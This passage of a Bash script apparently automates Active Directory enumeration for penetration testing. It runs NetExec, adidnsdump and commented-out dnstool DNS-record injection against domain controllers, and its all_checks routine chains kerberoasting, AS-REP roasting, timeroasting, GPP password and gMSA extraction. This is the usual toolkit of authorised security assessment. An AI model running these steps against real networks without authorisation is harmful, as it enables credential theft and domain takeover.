	then
		nxc smb $dc_hostname -u $user -p $password -k --use-kcache -M enum_av
	else
		nxc smb $dc_ip -u $user -p $password -M enum_av
	fi
	result
}

function DNS_enum {

	echo -e "\n$CYAN--Dumping DNS records...$NOCOLOR\n"
	if [ $auth_protocol == "KERBEROS" ]
	then
		echo -e "$RED DNS records not dumped due to Kerberos, need to find a way using ldapsearch...$NOCOLOR"
		echo -e "\n$CYAN--Checking now DNS record creation / modification without an account...$NOCOLOR\n"
		nxc ldap $ldap_hosts -d $domain -u $user -p $password -k -M dns-nonsecure | tee -a AD/DNS_nonsecure
		echo -e "$GREEN\nResult in AD/DNS_nonsecure$NOCOLOR"
	else
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip --outfile AD/DNS_records/"$domain"_base_records.csv
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip --forest --outfile AD/DNS_records/"$domain"_forest_records.csv
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip --legacy  --outfile AD/DNS_records/"$domain"_legacy_records.csv
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip -r --outfile AD/DNS_records/"$domain"_hidden_base_records.csv
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip --forest -r --outfile AD/DNS_records/"$domain"_hidden_forest_records.csv
		adidnsdump -u $domain\\$user -p $password ldap://$dc_ip --legacy  -r --outfile AD/DNS_records/"$domain"_hidden_legacy_records.csv
		echo -e "$GREEN\nDumped all DNS records in AD/DNS_records directory$NOCOLOR"
		
		echo -e "\n$CYAN--Checking now DNS record creation / modification without an account...$NOCOLOR\n"
		nxc ldap $ldap_hosts -d $domain -u $user -p $password -M dns-nonsecure | tee -a AD/DNS_nonsecure
		echo -e "$GREEN\nResult in AD/DNS_nonsecure$NOCOLOR"		
	fi
	result
	
#	echo -e "\n$CYAN--Trying to create a DNS record...$NOCOLOR\n"
#	if [ $auth_protocol == "KERBEROS" ]
#	then
#		dns_query=$(dnstool -u $domain\\$user -p $password -k --record 'TESTRECORD' --action query $dc_hostname)
#		if [ -n "$dns_query" ]
#		then
#			echo -e "$GREEN\nDNS record 'TESTRECORD' already exists...$NOCOLOR\n"
#		else
#			dnstool -u $domain\\$user -p $password -k --record 'TESTRECORD' --action add --data 10.10.16.3 $dc_hostname
#			dns_query=$(dnstool -u $domain\\$user -p $password -k --record 'TESTRECORD' --action query $dc_hostname)
#			if [ -n "$dns_query" ]
#			then
#				echo -e "$GREEN\nDNS record 'TESTRECORD' has been created...$NOCOLOR\n"
#				dnstool -u $domain\\$user -p $password -k --record 'TESTRECORD' --action ldapdelete --data 10.10.16.3 $dc_hostname
#				echo -e "$GREEN\nDNS record 'TESTRECORD' has been deleted...$NOCOLOR\n"
#			fi
#		fi
#	else
#		dns_query=$(dnstool -u $domain\\$user -p $password --record 'TESTRECORD' --action query $dc_ip)
#		if [ -n "$dns_query" ]
#		then
#			echo -e "$GREEN\nDNS record 'TESTRECORD' already exists...$NOCOLOR\n"
#		else
#			dnstool -u $domain\\$user -p $password --record 'TESTRECORD' --action add --data 10.10.16.3 $dc_ip
#			dns_query=$(dnstool -u $domain\\$user -p $password --record 'TESTRECORD' --action query $dc_ip)
#			if [ -n "$dns_query" ]
#			then
#				echo -e "$GREEN\nDNS record 'TESTRECORD' has been created...$NOCOLOR\n"
#				dnstool -u $domain\\$user -p $password --record 'TESTRECORD' --action ldapdelete --data 10.10.16.3 $dc_ip
#				echo -e "$GREEN\nDNS record 'TESTRECORD' has been deleted...$NOCOLOR\n"
#			fi
#		fi
#	fi
#	result
}


function all_checks {
	makedirs
	clock_sync
	GEN_HOSTS
	get_TGT
	get_LDAP_domains
	collect_Bloodhound_data
	ADCS_check
	cve_check
	LDAP_signing
	SMB_checks
	null_guest_auth_check
	echo -e "\n$YELLOW--Please remember to check NTLMv1 a la mano...$NOCOLOR\n" | tee -a "$LOG_FILE"
	get_WebClient_enabled
	get_spooler_enabled
	get_AD_users
	get_AD_users_desc
	get_privileged_users
	get_writable_objects
	get_AD_groups
	get_AD_computers
	get_PRE2K_AD_computers
	LAPS_check
	get_MAQ
	DNS_enum
	get_password_policy
	get_shares
	NETLOGON_writable_check
	get_GPP_passwords
	kerberoasting
	asrep_roasting
	timeroasting
	OS_obsolete
	get_gMSA
	get_delegations
	get_domain_trusts
	enum_AV
	echo -e "\n$GREEN--Enumeration fully complete, have fun ;)"
}

#all_checks
#OS_obsolete

#get_MAQ
#if [[ "$auth_protocol" == "KERBEROS" ]]
#then
#	DNS_PROB
#fi

#makedirs
#kerberoasting
#asrep_roasting
cve_check
#null_guest_auth_check
#get_shares
#get_spooler_enabled
#get_WebClient_enabled
#CHECK_COUNT_SMB .tmp/Kathryn.Spencer_smb_shares
#get_PRE2K_AD_computers
